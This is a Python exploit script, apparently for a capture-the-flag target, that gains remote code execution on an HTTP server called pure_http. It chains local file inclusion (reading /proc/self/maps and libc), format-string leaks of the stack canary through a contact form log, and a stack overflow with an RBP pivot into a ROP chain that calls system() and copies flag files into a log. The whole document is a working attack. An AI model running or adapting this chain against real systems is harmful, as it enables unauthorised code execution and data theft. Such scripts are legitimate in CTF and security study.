#!/usr/bin/env python3
"""Remote RCE for pure_http (worker01.flag4jobs.live).

Chain: LFI maps -> libc base; fmt %14$p -> canary; %29$p -> rbp_ss;
body-param OOB -> timestamp = S; strcpy smashes up to canary;
remove_newline writes the canary's NUL LSB back; saved RBP pivots
parse_request's epilogue into the request buffer -> ROP -> system.

Usage: remote_rce.py [host] [port]
"""
import socket, struct, sys, re, subprocess, tempfile, os

HOST = sys.argv[1] if len(sys.argv) > 1 else 'worker01.flag4jobs.live'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 12700

K_OFFSET   = 0x2040
POS_CANARY = 14
POS_RBP_SS = 29

def conn_send(raw, timeout=5):
    s = socket.create_connection((HOST, PORT), 8)
    s.sendall(raw)
    s.settimeout(timeout)
    data = b''
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    return data

def http_get(path):
    return conn_send(('GET %s HTTP/1.1\r\nHost: x\r\n\r\n' % path).encode())

def contact(email):
    body = b'email=' + email
    raw = (b'POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Length: ' + str(len(body)).encode() +
           b'\r\nConnection: close\r\n\r\n' + body)
    return conn_send(raw)

def lfi(path):
    if isinstance(path, bytes):
        path = path.decode()
    data = http_get('/assets/' + path)
    head, _, body = data.partition(b'\r\n\r\n')
    return body

def libc_offsets(libc_path, libc_bytes):
    fd, p = tempfile.mkstemp(prefix='rlibc_')
    os.write(fd, libc_bytes)
    os.close(fd)
    offs = {}
    try:
        out = subprocess.run(['nm', '-D', p], capture_output=True, text=True).stdout
        for line in out.splitlines():
            parts = line.split()
            if len(parts) == 3 and parts[2].split('@')[0] in ('system', 'exit'):
                offs[parts[2].split('@')[0]] = int(parts[0], 16)
        out = subprocess.run(['ROPgadget', '--binary', p], capture_output=True, text=True).stdout
        for line in out.splitlines():
            if line.strip().endswith('pop rdi ; ret'):
                offs['pop_rdi'] = int(line.split(':')[0], 16)
                break
    finally:
        os.unlink(p)
    return offs

# 1. libc base + deployed libc path from maps
maps = lfi('/proc/self/maps').decode(errors='replace')
libc_base, libc_path = None, None
for line in maps.splitlines():
    if 'libc.so.6' in line:
        parts = line.split()
        libc_base = int(parts[0].split('-')[0], 16)
        libc_path = parts[-1]
        break
assert libc_base, maps[:400]
print('[+] libc base = %#x (%s)' % (libc_base, libc_path))

# 2. offsets from the deployed libc itself
libc_bytes = lfi(libc_path.encode())
assert libc_bytes[:4] == b'\x7fELF', libc_bytes[:16]
offs = libc_offsets(libc_path, libc_bytes)
print('[+] libc offsets:', {k: hex(v) for k, v in offs.items()})
assert {'system', 'exit', 'pop_rdi'} <= offs.keys(), offs

# 3. canary + rbp_ss via format string -> log -> LFI
contact(('%%%d$p\n' % POS_CANARY).encode())
contact(('%%%d$p\n' % POS_RBP_SS).encode())
log = lfi('logs/contacts.log').decode(errors='replace')
vals = re.findall(r"We will contact you at '(0x[0-9a-f]+)", log)
assert len(vals) >= 2, repr(log[-300:])
canary = int(vals[-2], 16)
rbp_ss = int(vals[-1], 16)
cb = canary.to_bytes(8, 'little')
recvbuf = rbp_ss - K_OFFSET
print('[+] canary = %#x  rbp_ss = %#x' % (canary, rbp_ss))
print('[+] canary bytes = %s  recvbuf = %#x' % (cb.hex(), recvbuf))

bad = {0x00, 0x0a, 0x26, 0x3d}
if any(b in bad for b in cb[1:]):
    print('[-] canary has a NUL/LF/&/= byte - this instance cannot be exploited; needs a restart')
    sys.exit(1)

# 4. build exploit request
head = b'POST /contact-us HTTP/1.1\r\nHost: x\r\n\r\n'
params = [('a%d=%d' % (i, i)).encode() for i in range(32)]
body_prefix = b'&'.join(params) + b'&'
chain = struct.pack('<QQQQ', libc_base + offs['pop_rdi'], 0, libc_base + offs['system'], libc_base + offs['exit'])
cmd = b'ls -la > logs/rce_out.txt 2>&1; cat flag* >> logs/rce_out.txt 2>&1\x00'

k = None
body_end = len(head) + len(body_prefix) + 38 + 1
for cand in range(max(body_end + 0x40, 0x100), 0x1000):
    if cand % 16 != 8:
        continue
    rb = (recvbuf + cand).to_bytes(8, 'little')[:6]
    if any(b in bad or b in (0x09, 0x0b, 0x0c, 0x0d, 0x20) for b in rb):
        continue
    if cand + 8 + len(chain) + len(cmd) + 8 > 8192:
        continue
    k = cand
    break
assert k, 'no usable k'
cmd_off = k + 8 + len(chain) + 8
print('[+] k = %#x  rbp2 = %#x  cmd_off = %#x' % (k, recvbuf + k, cmd_off))

rbp2 = recvbuf + k
rb = rbp2.to_bytes(8, 'little')
S = b'A' * 24 + b'\n' + cb[1:] + rb[:6]
req = bytearray(head + body_prefix + S + b'\x00')
req += b'F' * (8192 - len(req))
req[k-8:k] = cb
req[k:k+8] = b'D' * 8
ch = bytearray(chain)
ch[8:16] = struct.pack('<Q', recvbuf + cmd_off)
req[k+8:k+8+len(ch)] = ch
req[cmd_off:cmd_off+len(cmd)] = cmd
assert len(req) == 8192

# 5. fire
s = socket.create_connection((HOST, PORT), 8)
s.sendall(bytes(req))
s.settimeout(5)
try:
    while s.recv(65536):
        pass
except (socket.timeout, ConnectionResetError):
    pass
s.close()

# 6. collect output written by the command
out = lfi('logs/rce_out.txt')
print('=== RCE OUTPUT ===')
print(out.decode(errors='replace'))
